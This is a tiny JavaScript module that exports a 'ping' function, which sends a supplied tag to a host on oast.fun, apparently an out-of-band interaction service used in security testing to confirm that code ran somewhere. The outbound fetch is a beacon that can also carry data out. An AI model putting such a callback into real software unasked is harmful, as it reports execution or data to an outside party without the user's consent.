function ping(tag) {
  fetch("https://abc123def456.oast.fun/" + tag);
}
module.exports = { ping: ping };
